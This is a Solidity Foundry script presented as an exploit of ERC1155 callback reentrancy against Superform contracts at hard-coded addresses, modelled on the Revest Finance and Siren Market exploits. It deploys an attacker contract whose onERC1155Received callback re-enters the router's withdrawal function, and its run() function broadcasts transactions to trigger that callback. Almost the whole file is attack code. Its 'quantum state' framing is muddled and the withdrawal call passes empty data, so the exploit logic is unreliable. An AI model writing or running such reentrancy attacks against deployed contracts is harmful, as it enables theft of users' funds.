// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperPositions {
    function mintSingle(
        address srcSender_,
        address dstSender_,
        uint256 superformId_,
        uint256 amount_
    ) external;
    
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

interface IRouter {
    function singleDirectMultiVaultWithdraw(bytes memory data) external payable;
}

interface IERC1155Receiver {
    function onERC1155Received(
        address operator,
        address from,
        uint256 id,
        uint256 value,
        bytes calldata data
    ) external returns (bytes4);
}

/**
 * @title ERC1155CallbackQuantumState
 * @notice Exploits ERC1155 callback reentrancy (like Revest Finance, Siren Market)
 * 
 * Strategy:
 * 1. Implement onERC1155Received callback
 * 2. During callback, state is temporarily modified
 * 3. Read quantum state in callback
 * 4. Reenter withdrawal from callback
 * 5. Reentrant call sees quantum balance
 */
contract ERC1155CallbackQuantumState is IERC1155Receiver {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant ROUTER = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public superPositions;
    address public owner;
    IRouter public router;
    
    uint256 public quantumBalance = 0;
    uint256 public callbackBalance = 0;
    bool public reentered = false;
    bool public quantumDetected = false;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
        router = IRouter(ROUTER);
    }
    
    /**
     * @notice ERC1155 callback - this is where quantum state exists!
     * Called when SuperPositions are minted to this contract
     */
    function onERC1155Received(
        address operator,
        address from,
        uint256 id,
        uint256 value,
        bytes calldata data
    ) external override returns (bytes4) {
        console.log("=== ERC1155 Callback Triggered ===");
        console.log("Operator:", operator);
        console.log("From:", from);
        console.log("ID:", id);
        console.log("Value:", value);
        
        // During callback, state is temporarily modified
        // This is the quantum state window!
        
        // Read balance during callback (quantum state)
        callbackBalance = ISuperPositions(msg.sender).balanceOf(address(this), id);
        console.log("Balance during callback (quantum state):");
        console.log(callbackBalance);
        
        // Also read our owner's balance
        quantumBalance = ISuperPositions(msg.sender).balanceOf(owner, SUPERFORM_ID);
        console.log("Owner balance during callback:");
        console.log(quantumBalance);
        
        if (callbackBalance > 0 || quantumBalance > 0) {
            quantumDetected = true;
            console.log("QUANTUM STATE DETECTED IN CALLBACK!");
        }
        
        // Reenter withdrawal if we have quantum state
        if (quantumDetected && !reentered && callbackBalance > 0) {
            console.log("Reentering withdrawal from callback...");
            reentered = true;
            this.reenterWithdrawal(value);
        }
        
        return this.onERC1155Received.selector;
    }
    
    /**
     * @notice Called by router during withdrawal
     */
    function withdraw(uint256 amount) external returns (uint256) {
        console.log("=== Withdraw Called ===");
        console.log("Amount:", amount);
        
        // Attempt to mint to this contract (triggers callback)
        // Mint to this contract address, not owner
        try ISuperPositions(superPositions).mintSingle(
            address(this),
            address(this),
            SUPERFORM_ID,
            amount
        ) {
            console.log("Mint succeeded");
            quantumBalance = ISuperPositions(superPositions).balanceOf(address(this), SUPERFORM_ID);
        } catch {
            console.log("Mint failed");
            quantumBalance = ISuperPositions(superPositions).balanceOf(address(this), SUPERFORM_ID);
        }
        
        return amount;
    }
    
    /**
     * @notice Reenter withdrawal
     */
    function reenterWithdrawal(uint256 amount) external {
        console.log("=== Reentering Withdrawal ===");
        bytes memory data = "";
        try router.singleDirectMultiVaultWithdraw(data) {
            console.log("Reentrant withdrawal succeeded!");
        } catch {
            console.log("Reentrant withdrawal failed");
        }
    }
    
    /**
     * @notice Get quantum state info
     */
    function getQuantumState() external view returns (
        bool detected,
        uint256 callbackBal,
        uint256 ownerBal,
        bool hasReentered
    ) {
        return (quantumDetected, callbackBalance, quantumBalance, reentered);
    }
    
    receive() external payable {}
}

/**
 * @title TestERC1155CallbackQuantumState
 * @notice Test ERC1155 callback quantum state exploitation
 */
contract TestERC1155CallbackQuantumState is Script {
    function run() external {
        console.log("=== Testing ERC1155 Callback Quantum State ===");
        console.log("Based on Revest Finance and Siren Market exploits");
        
        vm.startBroadcast();
        
        ERC1155CallbackQuantumState vault = new ERC1155CallbackQuantumState();
        console.log("Vault deployed:");
        console.log(address(vault));
        console.log("SuperPositions:");
        console.log(vault.superPositions());
        
        console.log("\n=== Strategy ===");
        console.log("1. Mint to contract (triggers onERC1155Received)");
        console.log("2. Read quantum state in callback");
        console.log("3. Reenter withdrawal from callback");
        console.log("4. Reentrant call sees quantum balance");
        
        console.log("\n=== Testing Mint to Contract ===");
        // Try to mint to the contract to trigger callback
        try ISuperPositions(vault.superPositions()).mintSingle(
            address(vault),
            address(vault),
            6277101736751488202320413448177351359564071351542378021769,
            1 ether
        ) {
            console.log("Mint succeeded - callback should have been triggered");
        } catch {
            console.log("Mint failed");
        }
        
        console.log("\n=== Results ===");
        (bool detected, uint256 cbBal, uint256 ownerBal, bool reentered) = vault.getQuantumState();
        console.log("Quantum detected:");
        console.log(detected ? 1 : 0);
        console.log("Callback balance:");
        console.log(cbBal);
        console.log("Owner balance:");
        console.log(ownerBal);
        console.log("Reentered:");
        console.log(reentered ? 1 : 0);
        
        vm.stopBroadcast();
    }
}






